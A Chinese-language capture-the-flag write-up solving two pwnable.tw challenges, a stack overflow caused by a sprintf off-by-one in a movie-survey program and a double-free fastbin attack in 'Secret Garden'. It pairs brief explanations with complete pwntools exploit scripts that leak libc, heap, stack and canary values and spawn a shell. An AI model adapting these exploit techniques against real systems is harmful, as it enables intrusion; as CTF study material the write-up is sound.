一道看似是堆题的栈溢出题(而且canary也是关的)，是一个写影评的程序(?)，只有一个函数，漏洞就是在survey函数中输出已经有多少条评论时用到了sprintf函数，由于buf大小是56bytes，如果cnt是三位数的话会造成buf溢出了一位，刚好会把’n’覆盖到name和comment读入时设定的大小的那个变量(叫它nclen吧- -)，所以name和comment的输入大小从60变成了110，造成了栈上的溢出。

![](./images/26.webp)

另外，刚开始时由于comment和reason(就是放评论和原因的那两个变量)在栈上，而且输入的时候末尾没有设置0，巧妙利用一下可以泄露栈地址和libc基址。在comment溢出后，可以覆盖到name的指针前泄露heap基址(虽然后来发现这个没什么用- -)。

由于reason的读入大小是由另一个变量控制的，所以不能直接控制reason溢出(reason是最后一个，溢出才能覆盖返回地址)，因为栈地址可以泄露出来，所以想到可以在reason里造一个假堆块，然后覆盖name指针到这个假块，最后free-malloc就把name变到reason里了，由于name的读入大小也改了，所以读入name就可以造成stack overflow。给了库其实可以直接one_gadget的，但远程泄露libc_base时被坑了一下，栈上选了几个才能用，还以为是one_gadget出问题了，才搞了普通ROP(- -)。

```python
#!/usr/bin/env python
from pwn import *
#context.log_level = 'debug'

r = remote('chall.pwnable.tw',10204)

def survey(name, age, reason, comment):
    r.recvuntil('Please enter your name: ')
    r.sendline(name)
    r.recvuntil('Please enter your age: ')
    r.sendline(str(age))
    r.recvuntil('Why did you came to see this movie? ')
    r.sendline(reason)
    r.recvuntil('Please enter your comment: ')
    r.sendline(comment)

def another(ans):
    r.recvuntil('Would you like to leave another comment? <y/n>: ')
    if ans:
        r.sendline('y')
    else:
        r.sendline('n')

survey('tover', 1, 'a'*31, 'aaa')
r.recvuntil('aaaa\n')
libc_base = u32(r.recv(4)) - 0x1b0d60  # . (_IO_2_1_stdout_)
print('[LEAK] libc_base -> '+hex(libc_base))
another(True)

survey('tover', 0, 'a'*55, 'aaa')
r.recvuntil('aaaa\n')
stack_reason = u32(r.recv(4)) - 0x70
print('[LEAK] stack_reason -> '+hex(stack_reason))
another(True)

for i in range(98):
    survey('tover\x00', 0, 'test\x00', 'test\x00')
    another(True)
    if i%10==0:
        print('[INFO] '+str(i))

def survey(name, reason, comment):  # enmm
    r.recvuntil('Please enter your name: ')
    r.sendline(name)
    r.recvuntil('Why did you came to see this movie? ')
    r.sendline(reason)
    r.recvuntil('Please enter your comment: ')
    r.sendline(comment)

survey('tover\x00', 'aaa', 'b'*83)
r.recvuntil('bbbb\n')
heap_base = u32(r.recv(4)) - 0x410
print('[LEAK] heap_base -> '+hex(heap_base))  # enmm no use
another(True)

def survey2(name, reason, comment):  # enmm
    r.recvuntil('Please enter your name: ')
    r.sendline(name)
    r.recvuntil('Why did you came to see this movie? ')
    r.send(reason)
    r.recvuntil('Please enter your comment: ')
    r.sendline(comment)

# fake_chunk on reason -> stack overflow
fake_chunk = p32(0)*3+p32(0x41)+p32(0)*15+p32(0x41)
survey2('tover\x00', fake_chunk, 'b'*84+p32(stack_reason+4*4))
another(True)

one_gadget = libc_base+0x5f065  # .
libc_system = libc_base+0x3a940
payload = flat(map(p32,[
    libc_system, 0xdeadbeef, stack_reason+84+4*3
]))
payload += '/bin/sh\x00'
survey('d'*68+payload, 'aaa', 'bbb')
#raw_input('#')
another(False)

r.interactive()
r.close()
```

# Secret Garden

堆题。在remove那里free掉name后没有置0，所以可以造成double free，感觉做法应该不唯一，我用的是fastbin attack的做法。

首先fastbin attack可以泄露堆地址，再来一个unsortedbin或smallbin的可以泄露libc基址，用fastbin attack可以改掉堆上某个flower的name指针，造成任意位置的读，可以读libc上environ的stack地址，然后读栈上的内容就可以读到各种东西了。最后在raise函数的栈里找个合适的地方，malloc一个fastbin大小的块就可以造成栈溢出覆盖返回地址，然后one_gadget get shell。

还有，由于用的时libc2.23，找大小时可以错位，由于64位程序的栈地址和libc地址开头都是0x7f，所以选择大小时0x70的块最合适，还有chunk的大小是int类型的，所以看4个bytes就好了，实际操作中发现想写的地方最后一个byte是随机的，需要一点运气才能跑出来，反正就是不知道怎么的就搞出来了 - -

```python
#!/usr/bin/env python
from pwn import *
#context.log_level = 'debug'

while True:
    try:
        #env = {'LD_LIBRARY_PATH':'.'}
        #r = process('./secretgarden',env=env)
        #gdb.attach(r)
        r = remote('chall.pwnable.tw',10203)

        def do_raise(nlen, name, color):
            r.recvuntil('Your choice : ')
            r.sendline('1')
            r.recvuntil('Length of the name :')
            r.sendline(str(nlen))
            r.recvuntil('The name of flower :')
            r.sendline(name)
            r.recvuntil('The color of the flower :')
            r.sendline(color)

        def do_visit():
            r.recvuntil('Your choice : ')
            r.sendline('2')

        def do_remove(index):
            r.recvuntil('Your choice : ')
            r.sendline('3')
            r.recvuntil('Which flower do you want to remove from the garden:')
            r.sendline(str(index))

        def do_clean():
            r.recvuntil('Your choice : ')
            r.sendline('4')

        def do_leave():
            r.recvuntil('Your choice : ')
            r.sendline('5')

        do_raise(0x100, 'ccc', 'CCC')
        do_raise(0x10, 'ddd', 'DDD')
        do_raise(0x100, 'eee', 'EEE')
        do_raise(0x10, 'fff', 'FFF')
        do_remove(0)
        do_remove(2)
        do_raise(0x100, '', 'C')
        do_visit()
        r.recvuntil('Name of the flower[4] :\n')
        libc_base = u64('\x00'+r.recv(5)+'\x00'*2) - 0x3c3c00  # .
        print('[LEAK] libc_base -> '+hex(libc_base))

        do_clean()
        do_raise(0x68, 'aaa', 'AAA')
        do_raise(0x68, 'bbb', 'BBB')
        do_remove(0)
        do_remove(2)
        do_remove(0)
        do_raise(0x68, '', 'A')
        do_visit()
        r.recvuntil('Name of the flower[5] :\n')
        heap_base = u64('\x00'+r.recv(5)+'\x00'*2) - 0x1000
        print('[LEAK] heap_base -> '+hex(heap_base))

        do_raise(0x68, '\x00'*8*11+p64(0x71), 'GGG')
        do_raise(0x68, 'hhh', 'HHH')
        do_remove(6)
        do_remove(7)
        do_remove(6)
        do_raise(0x68, p64(heap_base+0x1140), 'G')
        do_raise(0x68, p64(heap_base+0x1140), 'G')
        do_raise(0x68, p64(heap_base+0x1140), 'G')
        libc_environ = libc_base + 0x3c5f38  # .
        fake_chunk = p64(0)+p64(0x31)+p64(1)+p64(libc_environ)+'LEAK_STACK'
        do_raise(0x68, fake_chunk, 'G')
        do_visit()
        r.recvuntil('Name of the flower[1] :')
        stack_main_ret = u64(r.recv(6)+'\x00'*2) - 0xf0
        print('[LEAK] stack_main_ret -> '+hex(stack_main_ret))

        do_remove(8)
        do_remove(9)
        do_remove(8)
        canary_pos = stack_main_ret-0x1f
        do_raise(0x68, p64(heap_base+0x1140), 'I')
        do_raise(0x68, p64(heap_base+0x1140), 'I')
        do_raise(0x68, p64(heap_base+0x1140), 'I')
        fake_chunk = p64(0)+p64(0x31)+p64(1)+p64(canary_pos)+'FXXK_CANARY\x00'
        do_raise(0x68, fake_chunk, 'I')
        do_visit()
        r.recvuntil('Name of the flower[1] :')
        canary = '\x00'+r.recv(7)
        print('[LEAK] canary -> '+canary.encode('hex'))

        do_remove(14)
        do_remove(13)
        do_remove(14)
        fake_pos = stack_main_ret-0x4b
        print('[TEST] fake_pos -> '+hex(fake_pos))
        if fake_pos&0xff != 0xdd:
            r.close()
            continue

        #gdb.attach(r)
        do_raise(0x68, p64(fake_pos), 'J')
        do_raise(0x68, p64(fake_pos), 'J')
        do_raise(0x68, p64(fake_pos), 'J')
        #fake_chunk = 'a'*11+p64(0xdeadbeef)
        one_gadget = libc_base+0xef6c4
        fake_chunk = 'a'*11+p64(one_gadget)

        #raw_input('#')
        do_raise(0x68, fake_chunk, 'I')

        r.interactive()
        r.close()
        break
    except:
        continue
```

## 才搞了十五题，还是太菜了啊

## 流下没技术的眼泪.jpg
